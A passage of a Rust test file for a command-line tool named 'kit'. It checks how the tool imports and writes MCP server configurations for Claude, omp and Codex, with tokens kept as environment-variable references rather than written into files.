            && sec.join(" ") == "env.API_TOKEN=API_TOKEN env.DB_PASS=DB_PASS args[2]=MCP_1PASSWORD_KEY"
            && lk["yaml"].s().contains("  LOG: ${LOG_LEVEL:-info}\n")
            && lk["yaml"].s().contains("  - --workspace=AcmeCorpProduction2024\n")
            && !lk["yaml"].s().contains(&s1),
        &[&o],
    );
    t.w(&t.dir().join("m9.json"), "{\"mcpServers\": {\"\u{212A}ube\": {\"command\": \"x\"}}}\n");
    let o = t.kit_out(&["new", "mcp", "--config", &f("m9.json"), "--look"]);
    t.check("mcp paste: the name is made from A-Z, a-z, 0-9 only (the Kelvin sign is not a k)", o.rc == 0 && jp(&so(&o))["name"].s() == "ube", &[&o]);
    // stdin is read as UTF-8 (Windows PowerShell 5.1 would read it in the console's code page)
    let o = t.kit2_in("claude mcp add u8 -e NOTE=é漢 -- uvx u8-srv@2.0.0\n".as_bytes(), &["new", "mcp", "--config", "-", "--look"]);
    t.check("mcp paste --config -: read as UTF-8", jp(&o.out)["yaml"].s().contains("é漢"), &[&o]);
    // kit new: a failure is a failure (the error JSON only, exit not 0, nothing said to be made)
    let o = t.kit_out(&["new", "mcp", "dock", "--config", &m6, "--to", "nosuch", "--look"]);
    t.check(
        "mcp new --look --to nosuch: only the error JSON, exit 1",
        o.rc != 0 && one_line(&so(&o)) && so(&o).contains("\"code\": \"no_source\""),
        &[&o],
    );
    let o = t.kit(&["new", "mcp", "dock", "--config", &m6, "--to", "nosuch"]);
    t.check("mcp new --to nosuch: exit 1, nothing made", o.rc != 0 && !o.has("已建立") && !my("dock.yaml").exists(), &[&o]);
    let mut add_out = String::new();
    for n in ["github-server", "web", "events", "docs", "remote"] {
        add_out += &t.kit(&["add", "mcp", n]).text();
        add_out.push('\n');
    }
    let cjs = t.read(&h.join(".claude.json"));
    let cj = jp(&cjs);
    let npx = "cmd"; // (on Windows npx.cmd runs through cmd /c)
    let g = &cj["mcpServers"]["github-server"];
    t.check(
        "mcp Claude: stdio without type, env as ${VAR}",
        g["command"].s() == npx && g["env"]["GITHUB_PERSONAL_ACCESS_TOKEN"].s() == "${GITHUB_PERSONAL_ACCESS_TOKEN}" && g.ok() && !g.has("type"),
        &[&cjs],
    );
    let w = &cj["mcpServers"]["web"];
    t.check(
        "mcp Claude: http and sse with type, url, headers",
        w["type"].s() == "http" && w["url"].s() == "https://mcp.example.com/mcp" && w["headers"]["Authorization"].s() == "Bearer ${WEB_TOKEN}" && cj["mcpServers"]["events"]["type"].s() == "sse",
        &[&cjs],
    );
    let oms = t.read(&h.join(".omp/agent/mcp.json"));
    let om = jp(&oms);
    t.check(
        "mcp omp: the same",
        om["mcpServers"]["web"]["type"].s() == "http" && om["mcpServers"]["web"]["headers"]["X-Api-Key"].s() == "${WEB_API_KEY}" && om["mcpServers"]["github-server"]["command"].s() == npx,
        &[&oms],
    );
    let ct = t.read(&h.join(".codex/config.toml")).replace("\r\n", "\n");
    t.check(
        "mcp Codex http: url, bearer_token_env_var, env_http_headers, http_headers",
        ct.contains("[mcp_servers.web]\nurl = \"https://mcp.example.com/mcp\"\nbearer_token_env_var = \"WEB_TOKEN\"\n") && ct.contains("env_http_headers = { X-Api-Key = \"WEB_API_KEY\" }") && ct.contains("http_headers = { X-Plain = \"v1\" }"),
        &[&ct],
    );
    t.check(
        "mcp Codex stdio: an env that is ${ITSELF} -> env_vars",
        ct.contains("env_vars = [\"GITHUB_PERSONAL_ACCESS_TOKEN\"]") && ct.contains("env_vars = [\"DOCS_TOKEN\"]") && ct.contains("LOG_LEVEL = \"info\""),
        &[&ct],
    );
    t.check("mcp Codex: no SSE (left out, said once)", !ct.contains("mcp_servers.events") && add_out.contains("Codex 不能用 SSE 的 MCP：events"), &[&ct, &add_out]);
    let o = t.kit_out(&["list", "--json"]);
    let lj = jp(&so(&o));
    let mi = |n: &str| lj["items"].arr().iter().find(|x| x["kind"].s() == "mcp" && x["name"].s() == n).cloned().unwrap_or(J::Bad);
    let (g, w) = (mi("github-server"), mi("web"));
    t.check(
        "mcp list --json: type, vars, needs, packages (not installed)",
        g["type"].s() == "stdio"
            && g["vars"][0]["name"].s() == "GITHUB_PERSONAL_ACCESS_TOKEN"
            && g["needs"][0]["tool"].s() == "node"
            && g["packages"][0]["package"].s() == "@modelcontextprotocol/server-github"
            && g["packages"][0]["version"].s() == "1.2.3"
            && g["packages"][0]["ok"] == J::Bool(false)
            && w["type"].s() == "http"
            && w["packages"].arr().is_empty(),
        &[&o],
    );
    let o = t.kit(&["list"]);
    t.check(
        "mcp list: downloaded at each start, says how to install it",
        o.has("mcp:github-server 每次啟動時下載 @modelcontextprotocol/server-github（先裝好：kit install-deps mcp github-server）"),
        &[&o],
    );
    t.kit(&["new", "mcp", "skel"]);
    let y = t.read(&my("skel.yaml"));
    let c = t.kit(&["check", &msp]);
    t.check(
        "mcp skeleton: both forms, and it passes kit check",
        y.contains("command: （啟動 MCP server 的程式，例如 npx 或 uvx）") && y.contains("# type: http          # 或 sse") && c.rc == 0,
        &[&y, &c],
    );
    let _ = std::fs::remove_file(my("skel.yaml"));
    t.check("mcp: the secrets are in no file kit wrote", !holds(&[&h, &ms], &[s1, s2, s3]), &[]);
}
